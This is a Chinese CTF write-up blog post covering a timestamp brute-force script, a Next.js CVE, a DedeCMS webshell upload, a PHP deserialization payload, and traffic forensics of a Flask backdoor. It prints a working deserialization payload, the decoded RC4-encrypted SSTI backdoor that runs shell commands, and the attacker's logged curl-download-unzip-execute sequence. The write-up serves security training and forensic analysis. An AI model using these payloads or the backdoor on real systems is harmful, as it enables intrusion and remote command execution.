2025年12月的日历显示：

- 12月1日为周一。
- 第三个周末为12月20日（周六）和12月21日（周日）。
- 周一凌晨即为2025-12-22 00:00:00之后的时间段。
- 对应的时间戳起点约为：`1734796800000`(ms)。

由于`authenticate`函数的行为取决于`Date.now()`的返回值，我们可以编写脚本通过劫持`globalThis.Date.now`来模拟时间流逝，对该时间段内的每一毫秒进行暴力破解，直到生成的MD5匹配目标前缀。

```
#确保在包含release.js和release.wasm的目录下运行该脚本，并使用.mjs后缀以支持ES模块。
import crypto from 'node:crypto';
import { authenticate } from './release.js';

const start = new Date('2025-12-22T00:00:00').getTime();
const end   = new Date('2025-12-22T06:00:00').getTime();

console.log(
    `开始爆破时间戳区间：` +
    `[${new Date(start).toLocaleString()}] -> ` +
    `[${new Date(end).toLocaleString()}]`
);

for (let ts = start; ts <= end; ts++) {

    globalThis.Date.now = () => ts;

    try {
        const result = authenticate('admin', 'admin');

        const obj = JSON.parse(result);
        const json = JSON.stringify(obj);
        const md5 = crypto.createHash('md5').update(json).digest('hex');

        if (md5.startsWith('ccaf33e3512e31f3')) {
            console.log('\n命中目标时间戳');
            console.log('timestamp(ms):', ts);
            console.log('对应时间:', new Date(ts).toLocaleString());
            console.log('check(md5):', md5);
            console.log(`flag{${md5}}`);
            process.exit(0);
        }
    } catch (_) {
    }
    if (ts % 100000 === 0) {
        process.stdout.write('.');
    }
}
console.log('\n没找到扩大区间');

#flag{ccaf33e3512e31f36228f0b97ccbc8f1}
```

# Web安全

## *redjs*

> 小明在服务器上部署了一个常用的框架，请你帮忙看看是否有问题。

进去题目会发现一个大大的Next标志，大胆猜测一下是最近很火的CVE，掏出`Next.js ExploitTool`一把梭
![image](https://img2024.cnblogs.com/blog/3742966/202601/3742966-20260106172842997-1703569044.png)

```
flag{ca52bc54-e7c5-4277-ba4c-ac0e4ead5e93}
```

## *dedecms*

随便注册一个账户后，在欢迎新朋友那里发现可以用户`Aa123456789`
![image](https://img2024.cnblogs.com/blog/3742966/202601/3742966-20260106173339234-1516716175.png)
然后找到后台管理地址`/dede/index.php`
弱口令获得`Aa123456789`的密码也是`Aa123456789`
然后在内容管理找到普通文章点击添加发布文章，在缩略图这里上传一句话图片马，抓包改成`.php`后缀即可
![image](https://img2024.cnblogs.com/blog/3742966/202601/3742966-20260106173543555-781814455.png)
找到上传文件的位置，蚁剑连接即可
![image](https://img2024.cnblogs.com/blog/3742966/202601/3742966-20260106173812013-890488092.png)

## *hellogate*

可以抓包也可以下载图片，发现图片最下端有`php`代码

```
<?php
error_reporting(0);
class A {
    public $handle;
    public function triggerMethod() {
        echo "" . $this->handle;
    }
}
class B {
    public $worker;
    public $cmd;
    public function __toString() {
        return $this->worker->result;
    }
}
class C {
    public $cmd;
    public function __get($name) {
        echo file_get_contents($this->cmd);
    }
}
$raw = isset($_POST['data']) ? $_POST['data'] : '';
header('Content-Type: image/jpeg');
readfile("muzujijiji.jpg");
highlight_file(__FILE__);
$obj = unserialize($_POST['data']);
$obj->triggerMethod();
```

发现是php反序列化

```
<?php
class A {
    public $handle;
}

class B {
    public $worker;
    public $cmd;
}

class C {
    public $cmd;
}

// 要读取的文件路径
$file_to_read = "/flag";          // 示例：/flag、flag.php、/etc/passwd 等

// 构造对象链
$c = new C();
$c->cmd = $file_to_read;

$b = new B();
$b->worker = $c;

$a = new A();
$a->handle = $b;

$payload = serialize($a);

echo $payload . "\n";
?>
#O:1:"A":1:{s:6:"handle";O:1:"B":2:{s:6:"worker";O:1:"C":1:{s:3:"cmd";s:5:"/flag";}s:3:"cmd";s:0:"";}}
```

最终payload

```
data=O:1:"A":1:{s:6:"handle";O:1:"B":2:{s:6:"worker";O:1:"C":1:{s:3:"cmd";s:5:"/flag";}s:3:"cmd";s:0:"";}}
```

post请求提交，即可获得flag
![image](https://img2024.cnblogs.com/blog/3742966/202601/3742966-20260106175053383-665569195.png)

# 流量分析

## *SnakeBackdoor-1*

> 近期发现公司网络出口出现了异常的通信，现需要通过分析出口流量包，对失陷服务器进行定位。现在需要你从网络攻击数据包中找出漏洞攻击的会话，分析会话编写exp或数据包重放，查找服务器上安装的后门木马，然后分析木马外联地址和通信密钥以及木马启动项位置。 攻击者爆破成功的后台密码是什么？

过滤出http流量，发现`/admin/login`之后`302`就到`/admin/panel`了
![image](https://img2024.cnblogs.com/blog/3742966/202601/3742966-20260107180652318-1959024723.png)
追踪流，成功发现密码
![image](https://img2024.cnblogs.com/blog/3742966/202601/3742966-20260107180933154-961782826.png)

```
flag{zxcvbnm123}
```

## *SnakeBackdoor-2*

> 攻击者通过漏洞利用获取Flask应用的`SECRET_KEY`是什么

首先攻击者通过漏洞利用**获取**，所以大概率是`POST`请求
我们过滤出POST请求，然后再搜索一下`SECRET_KEY`关键字，锁定流量包
![image](https://img2024.cnblogs.com/blog/3742966/202601/3742966-20260107182045506-773036725.png)
然后追踪流,成功找到flag
![image](https://img2024.cnblogs.com/blog/3742966/202601/3742966-20260107182226721-1844495920.png)

```
flag{c6242af0-6891-4510-8432-e1cdf051f160}
```

## *SnakeBackdoor-3*

> 攻击者植入的木马使用了加密算法来隐藏通讯内容。请分析注入Payload，给出该加密算法使用的密钥字符串(Key)

已知攻击者是模板注入的payload，攻击的目录为`preview`，那么就过滤一下这个关键词，果真找到个数据包过大的可疑流量
![image](https://img2024.cnblogs.com/blog/3742966/202601/3742966-20260107183553543-1199195567.png)
追踪流，看见被加密的密钥字符串(key)

核心解密是`修复填充 -> 逆序 -> Base64解码 -> Zlib解压`

```
import base64
import zlib
import re

def full_decode(data):
    current = data

    while True:
        try:
            current = current.strip()
            missing_padding = len(current) % 4
            if missing_padding:
                current += '=' * (4 - missing_padding)

            decoded = base64.b64decode(current[::-1])
            decompressed = zlib.decompress(decoded).decode('utf-8', errors='ignore')

            match = re.search(r"\(b'([^']+)'\)", decompressed)

            if match:
                current = match.group(1)
            else:
                return decompressed

        except Exception:
            return current

raw_input = "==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"

print(full_decode(raw_input))
```

编写脚本解密后还原的恶意代码如下

```
global exc_class
global code
import os,binascii
exc_class, code = app._get_exc_class_and_code(404)
RC4_SECRET = b'v1p3r_5tr1k3_k3y'
def rc4_crypt(data: bytes, key: bytes) -> bytes:
        S = list(range(256))
        j = 0
        for i in range(256):
                j = (j + S[i] + key[i % len(key)]) % 256
                S[i], S[j] = S[j], S[i]
        i = j = 0
        res = bytearray()
        for char in data:
                i = (i + 1) % 256
                j = (j + S[i]) % 256
                S[i], S[j] = S[j], S[i]
                res.append(char ^ S[(S[i] + S[j]) % 256])
        return bytes(res)
def backdoor_handler():
        if request.headers.get('X-Token-Auth') != '3011aa21232beb7504432bfa90d32779':
                return "Error"
        enc_hex_cmd = request.form.get('data')
        if not enc_hex_cmd:
                return ""
        try:
                enc_cmd = binascii.unhexlify(enc_hex_cmd)
                cmd = rc4_crypt(enc_cmd, RC4_SECRET).decode('utf-8', errors='ignore')
                output_bytes = getattr(os, 'popen')(cmd).read().encode('utf-8', errors='ignore')
                enc_output = rc4_crypt(output_bytes, RC4_SECRET)
                return binascii.hexlify(enc_output).decode()
        except:
                return "Error"
app.error_handler_spec[None][code][exc_class]=lambda error: backdoor_handler()
```

可以看到RC4\_SECRET的值为`v1p3r_5tr1k3_k3y`

```
flag{v1p3r_5tr1k3_k3y}
```

## *SnakeBackdoor-4*

> 攻击者上传了一个二进制后门，请写出木马进程执行的本体文件的名称，结果提交形式：flag{xxxxx}，仅写文件名不加路径

知道rc4的密钥了，在流量包中找到了命令执行的包，发现是data=密文,筛选出data关键词，逐个解密一下
![image](https://img2024.cnblogs.com/blog/3742966/202601/3742966-20260107204302025-1214073658.png)
![image](https://img2024.cnblogs.com/blog/3742966/202601/3742966-20260107204330403-1331708899.png)

```
acad614ef3d82c8445d275713899f04d0d3819fc3726cf57634b189e0e95cc1f93e57656105246251f453a8396a43a6534  ➟ curl 192.168.1.201:8080/shell.zip -o /tmp/123.zip
bab6694ba3c938e64b8d257b7cccee460f6347f4363ed21c300c099f129b99028eb57408024e1c32061a  ➟  unzip -P nf2jd092jd01 -d /tmp /tmp/123.zip
a2ae330da7846599188b26257a88f10b50790cb47e6a97177e1053c351  ➟  mv /tmp/shell /tmp/python3.13
acb07e4db7c93ece4bcc37246687ae0649614caa3430ce4b   ➟   chmod +x /tmp/python3.13
e0ac7e52fc996cc2038c2d7a3899ed  ➟  /tmp/python3.13
```

最后锁定文件名为`python3.13`

```
flag{python3.13}
```

> **结语：**
> 希望各位多多批评指正，我还要多练啊，这题不简单啊，哭死(;´༎ຶД༎ຶ`)

posted @
2026-01-07 20:57 
[Havocsec](https://www.cnblogs.com/Havoc) 
阅读(151) 
评论(0) 
 
[收藏](javascript:void(0)) 
[举报](https://report.cnblogs.com?targetLink=https%3A%2F%2Fwww.cnblogs.com%2FHavoc%2Farticles%2F19422254&targetId=19422254&targetType=0)

